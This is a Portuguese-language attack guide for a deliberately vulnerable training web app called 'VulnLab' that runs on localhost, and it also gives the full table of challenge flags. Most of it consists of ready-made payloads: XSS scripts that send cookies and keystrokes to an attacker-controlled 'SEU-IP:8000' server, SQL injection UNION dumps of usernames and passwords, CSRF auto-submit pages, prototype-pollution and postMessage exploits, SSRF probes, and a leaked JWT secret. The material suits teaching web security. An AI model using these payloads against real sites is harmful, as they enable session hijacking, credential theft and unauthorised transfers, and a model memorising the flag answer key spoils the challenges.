# Guia de Ataques - VulnLab

> Acesse: `http://localhost:8080` apos rodar `docker-compose up --build`

---

## 1. XSS Stored (Roubo de Cookies)

**Onde:** `/challenges/xss.html` - Mural de comentarios

```html
<!-- Alert basico -->
<script>alert('XSS')</script>

<!-- Roubar cookie -->
<img src=x onerror="alert(document.cookie)">

<!-- Enviar cookie para seu servidor -->
<script>new Image().src='http://SEU-IP:8000/?c='+document.cookie</script>

<!-- Roubar flags do admin -->
<script>fetch('/api/admin/flags').then(r=>r.json()).then(d=>alert(JSON.stringify(d)))</script>

<!-- Keylogger -->
<script>document.onkeypress=e=>fetch('http://SEU-IP:8000/?k='+e.key)</script>

<!-- Defacement -->
<script>document.body.innerHTML='<h1>HACKED</h1>'</script>
```

---

## 2. SQL Injection

**Onde:** `/challenges/sqli.html`

### Busca de Produtos
```sql
-- Erro para confirmar vulnerabilidade
'

-- Bypass basico
' OR '1'='1

-- Listar usuarios e senhas
' UNION SELECT 1,username,password,email,role FROM users--

-- Listar todas as tabelas
' UNION SELECT 1,table_name,3,4,5 FROM information_schema.tables WHERE table_schema='vulndb'--

-- Pegar flags
' UNION SELECT 1,challenge,flag,points,5 FROM flags--
```

### Login Bypass
```
Usuario: admin' --
Senha: qualquercoisa

Usuario: ' OR '1'='1' --
Senha: x
```

---

## 3. Prototype Pollution

**Onde:** `/challenges/prototype.html`
**Requer:** lodash <= 4.17.4 (CVE-2018-3721)

```bash
# Poluir prototype e pegar flags
curl -s "http://localhost:8080/api/settings" -X POST -H "Content-Type: application/json" -d '{"__proto__": {"isAdmin": true}}'
curl -s "http://localhost:8080/api/admin/flags"
```

Ou pelo browser com payload: `{"__proto__": {"isAdmin": true}}`

---

## 4. DOM Clobbering

**Onde:** `/challenges/dom-clobbering.html`

```html
<!-- Sobrescrever window.config.isAdmin -->
<form id="config"><input name="isAdmin" value="1"></form>

<!-- Alternativa com anchor -->
<a id=config></a><a id=config name=isAdmin href=x></a>
```

Clique em "Verificar Acesso Admin" apos inserir.

---

## 5. postMessage Exploitation

**Onde:** `/challenges/postmessage.html`

### Via Console do Browser (F12)
```javascript
// Roubar dados sensiveis
window.postMessage({type: 'getUserData'}, '*')

// Executar codigo arbitrario
window.postMessage({type: 'eval', code: 'alert(document.domain)'}, '*')

// Injetar HTML (XSS)
window.postMessage({type: 'updateSettings', innerHTML: '<img src=x onerror=alert(1)>'}, '*')
```

### Pagina Externa Atacante
```html
<iframe src="http://localhost:8080/challenges/postmessage.html" id="target"></iframe>
<script>
  setTimeout(() => {
    document.getElementById('target').contentWindow.postMessage({type:'getUserData'}, '*');
  }, 1000);

  window.onmessage = e => console.log('DADOS ROUBADOS:', e.data);
</script>
```

---

## 6. CSRF (Cross-Site Request Forgery)

**Onde:** `/challenges/csrf.html`

### Pagina Maliciosa
```html
<!DOCTYPE html>
<html>
<body onload="document.getElementById('f').submit()">
  <h1>Voce ganhou um iPhone!</h1>

  <!-- Transferir dinheiro da vitima -->
  <form id="f" action="http://localhost:8080/api/transfer" method="POST" style="display:none">
    <input name="recipient" value="hacker">
    <input name="amount" value="99999">
  </form>
</body>
</html>
```

### Via Imagem (GET)
```html
<img src="http://localhost:8080/api/change-email?email=hacker@evil.com">
```

---

## 7. IDOR (Insecure Direct Object Reference)

**Onde:** API direta

```bash
# Ver dados do admin (id=1)
curl http://localhost:8080/api/users/1

# Ver todos os usuarios
curl http://localhost:8080/api/users/2
curl http://localhost:8080/api/users/3
curl http://localhost:8080/api/users/5  # flag_keeper tem a flag na senha!
```

---

## 8. Directory Listing

**Onde:** Navegador

```
http://localhost:8080/files/
```

Voce encontrara arquivos sensiveis expostos incluindo `flag.txt`.

---

## 9. Open Redirect

**Onde:** API direta

```
http://localhost:8080/api/redirect?url=http://evil.com
```

Usado para phishing - vitima ve URL confiavel mas vai para site malicioso.

---

## 10. SSRF (Server-Side Request Forgery)

**Onde:** API direta

```bash
# Acessar servicos internos
curl "http://localhost:8080/api/fetch-url?url=http://database:3306"
curl "http://localhost:8080/api/fetch-url?url=http://backend:3000/api/config"

# Scan de portas internas
curl "http://localhost:8080/api/fetch-url?url=http://192.168.1.1"
```

---

## 11. Informacoes Expostas

```bash
# Config sensivel da API
curl http://localhost:8080/api/config

# Status do Nginx
curl http://localhost:8080/nginx-status
```

---

## 12. Broken Authentication

### JWT Fraco
```bash
# Fazer login e pegar token
curl -X POST http://localhost:8080/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin123"}'

# Secret do JWT: super_secret_key_123
# Decodificar em jwt.io e modificar role para admin
```

### Cookie Inseguro
```javascript
// Cookie acessivel via JS (httpOnly=false)
console.log(document.cookie)
```

---

## Combos Avancados

### XSS + Roubo de Sessao
```html
<script>
fetch('http://SEU-IP:8000/steal?cookie='+document.cookie+'&url='+location.href)
</script>
```

### XSS + CSRF
```html
<script>
fetch('/api/transfer', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({recipient:'hacker', amount:10000})
})
</script>
```

### Prototype Pollution + Bypass de Auth
```json
{"__proto__": {"isAdmin": true, "role": "admin"}}
```

### SQLi + Dump Completo
```sql
' UNION SELECT 1,GROUP_CONCAT(username,':',password),3,4,5 FROM users--
```

---

## Flags

| Desafio | Flag | Pontos |
|---------|------|--------|
| XSS | `FLAG{xss_st0r3d_1s_d4ng3r0us}` | 100 |
| SQLi | `FLAG{sql_1nj3ct10n_m4st3r}` | 150 |
| Prototype | `FLAG{pr0t0typ3_p0llut10n_pwn3d}` | 200 |
| DOM Clobbering | `FLAG{d0m_cl0bb3r1ng_m4st3r}` | 150 |
| postMessage | `FLAG{p0stm3ss4g3_0r1g1n_byp4ss}` | 100 |
| CSRF | `FLAG{csrf_f0rg3ry_succ3ss}` | 100 |
| IDOR | `FLAG{1d0r_4cc3ss_c0ntr0l_f41l}` | 100 |
| Auth Bypass | `FLAG{br0k3n_4uth_byp4ss3d}` | 150 |
| Dir Listing | `FLAG{d1r3ct0ry_l1st1ng_3xp0s3d}` | 50 |
| Master | `FLAG{y0u_f0und_4ll_th3_s3cr3ts}` | 500 |

---

## Ferramentas

```bash
# Servidor para receber dados roubados
python3 -m http.server 8000

# Interceptar requests
burpsuite

# SQLi automatizado
sqlmap -u "http://localhost:8080/api/search?q=test" --dbs
```

---

**Divirta-se hackeando!** 🎯
